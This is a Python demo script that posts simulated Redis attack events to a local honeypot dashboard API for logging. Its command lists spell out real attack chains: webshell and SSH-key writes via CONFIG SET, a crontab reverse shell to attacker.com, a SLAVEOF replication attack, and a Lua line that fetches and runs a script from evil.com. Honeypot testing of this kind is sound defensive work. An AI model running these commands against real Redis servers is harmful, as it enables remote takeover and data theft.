#!/usr/bin/env python3
"""
Redis Honeypot Attack Demo
==========================
Demonstrates Redis unauthorized access and exploitation.
"""
import asyncio
import random
import httpx
import argparse

API_URL = "http://localhost:8000"
DEFAULT_PORT = 6379

# Redis commands used in attacks
REDIS_RECON_COMMANDS = [
    "INFO",
    "INFO server",
    "INFO replication",
    "INFO clients",
    "CLIENT LIST",
    "CONFIG GET *",
    "CONFIG GET dir",
    "CONFIG GET dbfilename",
    "DBSIZE",
    "KEYS *",
    "DEBUG SLEEP 0",
]

# Malicious Redis commands
REDIS_EXPLOIT_COMMANDS = [
    # Data access
    "KEYS *",
    "GET session:admin",
    "HGETALL user:1",
    "SMEMBERS admin_users",
    "LRANGE queue:jobs 0 -1",
    
    # Webshell via Redis
    "CONFIG SET dir /var/www/html/",
    "CONFIG SET dbfilename shell.php",
    "SET payload '<?php system($_GET[\"cmd\"]); ?>'",
    "SAVE",
    
    # SSH key injection
    "CONFIG SET dir /root/.ssh/",
    "CONFIG SET dbfilename authorized_keys",
    "SET sshkey 'ssh-rsa AAAAB3NzaC1yc2EAAAADAQABAAABAQ... attacker@evil.com'",
    "SAVE",
    
    # Crontab injection
    "CONFIG SET dir /var/spool/cron/",
    "CONFIG SET dbfilename root",
    "SET cron '\\n\\n*/1 * * * * /bin/bash -i >& /dev/tcp/attacker.com/4444 0>&1\\n\\n'",
    "SAVE",
]

# Replication attack (CVE-2022-0543 style)
REPLICATION_ATTACK = [
    "SLAVEOF attacker.com 6379",
    "REPLCONF listening-port 6379",
    "PSYNC ? -1",
]

# Lua script RCE
LUA_RCE_COMMANDS = [
    "EVAL \"return os.execute('id')\" 0",
    "EVAL \"return io.popen('whoami'):read('*a')\" 0",
    "EVAL \"dofile('/etc/passwd')\" 0",
    "SCRIPT LOAD \"return os.execute('wget http://evil.com/shell.sh -O /tmp/shell.sh && sh /tmp/shell.sh')\"",
]

FAKE_IPS = [
    "185.220.101.{}",
    "45.227.253.{}",
    "103.152.118.{}",
    "198.51.100.{}",
    "23.129.64.{}",
]


def random_ip():
    return random.choice(FAKE_IPS).format(random.randint(1, 254))


async def log_attack(port: int, source_ip: str, attack_type: str, command: str = None, payload: str = None):
    """Log attack to API."""
    data = {
        "honeypot_port": port,
        "source_ip": source_ip,
        "source_port": random.randint(30000, 65000),
        "attack_type": attack_type,
        "protocol": "redis",
    }
    if command:
        data["command"] = command
    if payload:
        data["payload"] = payload

    async with httpx.AsyncClient(timeout=5.0) as client:
        response = await client.post(f"{API_URL}/api/attacks/log", json=data)
        return response.status_code == 201


async def demo_unauthorized_access(port: int):
    """Demonstrate unauthorized Redis access."""
    print(f"\n🔓 Redis Unauthorized Access Demo (Port {port})")
    print("=" * 50)
    print("Simulating attacker accessing unprotected Redis...\n")
    
    source_ip = random_ip()
    print(f"  Attacker IP: {source_ip}\n")
    
    # Connection
    await log_attack(port, source_ip, "connection")
    print("  1️⃣  Connected to Redis (no authentication required!)")
    await asyncio.sleep(0.3)
    
    # Reconnaissance
    print("\n  2️⃣  Gathering server information:")
    for cmd in REDIS_RECON_COMMANDS[:6]:
        await log_attack(port, source_ip, "unauthorized_access", command=cmd)
        print(f"      → {cmd}")
        await asyncio.sleep(0.2)
    
    print(f"\n✅ Demonstrated reconnaissance on unprotected Redis")


async def demo_data_theft(port: int):
    """Demonstrate Redis data extraction."""
    print(f"\n📤 Redis Data Theft Demo (Port {port})")
    print("=" * 50)
    print("Simulating attacker extracting cached data...\n")
    
    source_ip = random_ip()
    
    data_commands = [
        ("KEYS *", "Listing all keys"),
        ("KEYS session:*", "Finding session tokens"),
        ("GET session:admin_token", "Stealing admin session"),
        ("KEYS user:*", "Finding user data"),
        ("HGETALL user:1", "Dumping user profile"),
        ("KEYS api_key:*", "Finding API keys"),
        ("GET api_key:production", "Stealing production API key"),
        ("LRANGE job_queue 0 -1", "Dumping job queue"),
    ]
    
    for cmd, desc in data_commands:
        await log_attack(port, source_ip, "data_exfiltration", command=cmd)
        print(f"  📦 {desc}")
        print(f"     → {cmd}")
        await asyncio.sleep(0.2)
    
    print(f"\n✅ Demonstrated data extraction from Redis")


async def demo_webshell_upload(port: int):
    """Demonstrate webshell upload via Redis."""
    print(f"\n🐚 Redis Webshell Upload Demo (Port {port})")
    print("=" * 50)
    print("Simulating PHP webshell deployment via Redis...\n")
    
    source_ip = random_ip()
    print(f"  Attacker IP: {source_ip}\n")
    
    # Webshell attack chain
    steps = [
        ("CONFIG GET dir", "Checking current directory"),
        ("CONFIG SET dir /var/www/html/", "Setting web directory"),
        ("CONFIG SET dbfilename shell.php", "Setting filename"),
        ("SET payload '<?php system($_GET[cmd]); ?>'", "Injecting PHP code"),
        ("SAVE", "Writing webshell to disk"),
    ]
    
    for i, (cmd, desc) in enumerate(steps, 1):
        await log_attack(port, source_ip, "exploit", command=cmd)
        print(f"  {i}️⃣  {desc}")
        print(f"      → {cmd}")
        await asyncio.sleep(0.3)
    
    print("\n  ⚠️  Webshell deployed at: http://target/shell.php?cmd=id")
    print(f"\n✅ Demonstrated webshell upload via Redis")


async def demo_ssh_key_injection(port: int):
    """Demonstrate SSH key injection via Redis."""
    print(f"\n🔑 Redis SSH Key Injection Demo (Port {port})")
    print("=" * 50)
    print("Simulating SSH authorized_keys injection...\n")
    
    source_ip = random_ip()
    print(f"  Attacker IP: {source_ip}\n")
    
    fake_key = "ssh-rsa AAAAB3NzaC1yc2EAAAADAQABAAABAQDf... attacker@evil.com"
    
    steps = [
        ("CONFIG SET dir /root/.ssh/", "Targeting SSH directory"),
        ("CONFIG SET dbfilename authorized_keys", "Setting authorized_keys file"),
        (f"SET sshkey '\\n\\n{fake_key}\\n\\n'", "Injecting SSH public key"),
        ("SAVE", "Writing authorized_keys"),
    ]
    
    for i, (cmd, desc) in enumerate(steps, 1):
        await log_attack(port, source_ip, "exploit", command=cmd[:100])
        print(f"  {i}️⃣  {desc}")
        print(f"      → {cmd[:60]}{'...' if len(cmd) > 60 else ''}")
        await asyncio.sleep(0.3)
    
    print("\n  ⚠️  Attacker can now SSH as root!")
    print(f"\n✅ Demonstrated SSH key injection via Redis")


async def demo_replication_attack(port: int):
    """Demonstrate Redis replication attack."""
    print(f"\n🔄 Redis Replication Attack Demo (Port {port})")
    print("=" * 50)
    print("Simulating master-slave replication attack...\n")
    
    source_ip = random_ip()
    print(f"  Attacker IP: {source_ip}\n")
    
    print("  This attack makes the target Redis a slave of attacker's Redis,")
    print("  allowing arbitrary module loading and code execution.\n")
    
    for cmd in REPLICATION_ATTACK:
        await log_attack(port, source_ip, "replication_attack", command=cmd)
        print(f"  → {cmd}")
        await asyncio.sleep(0.3)
    
    # Module loading
    await log_attack(port, source_ip, "exploit", command="MODULE LOAD /tmp/exp.so")
    print("  → MODULE LOAD /tmp/exp.so")
    await log_attack(port, source_ip, "command_execution", command="system.exec 'id'")
    print("  → system.exec 'id'")
    
    print(f"\n✅ Demonstrated replication-based code execution")


async def demo_lua_rce(port: int):
    """Demonstrate Lua script RCE."""
    print(f"\n📜 Redis Lua Script RCE Demo (Port {port})")
    print("=" * 50)
    print("Simulating Lua sandbox escape (CVE-2022-0543)...\n")
    
    source_ip = random_ip()
    print(f"  Attacker IP: {source_ip}\n")
    
    for cmd in LUA_RCE_COMMANDS:
        await log_attack(port, source_ip, "rce_attempt", command=cmd)
        print(f"  🔴 {cmd[:60]}{'...' if len(cmd) > 60 else ''}")
        await asyncio.sleep(0.3)
    
    print(f"\n✅ Demonstrated Lua-based code execution attempts")


async def main():
    parser = argparse.ArgumentParser(description="Redis Honeypot Attack Demo")
    parser.add_argument("--port", type=int, default=DEFAULT_PORT, help="Redis honeypot port")
    parser.add_argument("--demo", choices=["access", "theft", "webshell", "ssh", "replica", "lua", "all"],
                        default="all", help="Demo type to run")
    args = parser.parse_args()

    print("\n" + "=" * 60)
    print("       REDIS HONEYPOT ATTACK DEMONSTRATION")
    print("=" * 60)
    print(f"Target Port: {args.port}")
    print(f"API: {API_URL}")

    if args.demo in ["access", "all"]:
        await demo_unauthorized_access(args.port)

    if args.demo in ["theft", "all"]:
        await demo_data_theft(args.port)

    if args.demo in ["webshell", "all"]:
        await demo_webshell_upload(args.port)

    if args.demo in ["ssh", "all"]:
        await demo_ssh_key_injection(args.port)

    if args.demo in ["replica", "all"]:
        await demo_replication_attack(args.port)

    if args.demo in ["lua", "all"]:
        await demo_lua_rce(args.port)

    print("\n" + "=" * 60)
    print("Demo complete! Check the dashboard for attack logs.")
    print("=" * 60 + "\n")


if __name__ == "__main__":
    asyncio.run(main())
